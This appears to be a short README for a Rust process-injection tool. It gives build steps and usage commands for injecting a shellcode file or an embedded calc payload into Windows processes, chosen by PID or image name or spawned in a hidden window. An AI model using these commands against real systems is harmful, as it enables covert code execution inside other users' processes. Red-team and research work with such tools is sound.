### Compilation steps:
```
$env:RUSTFLAGS="-C target-feature=+crt-static"
cargo build --release
```
## Usage:
The `-e` option can be used in any of the cases via PID, Image Name, Spawn

### Find process
```
ghostlybuffer-rs.exe list
```
### Target process by PID with Shellcode File
```
ghostlybuffer-rs.exe run -p 44536 -s "shellcode_file" -c "C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\cdb.exe"
```

### Target Process by PID with Embedded Shellcode (calc.exe by default)
```
ghostlybuffer-rs.exe run -p 44536 -e -c "C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\cdb.exe"
```

## Target by image name
```
ghostlybuffer-rs.exe run -i "regedit.exe" -s "shellcode_file" -c "C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\cdb.exe"
```

## Spawn hidden window
```
ghostlybuffer-rs.exe spawn "regedit.exe" -s "shellcode_file" -c "C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\cdb.exe"
```

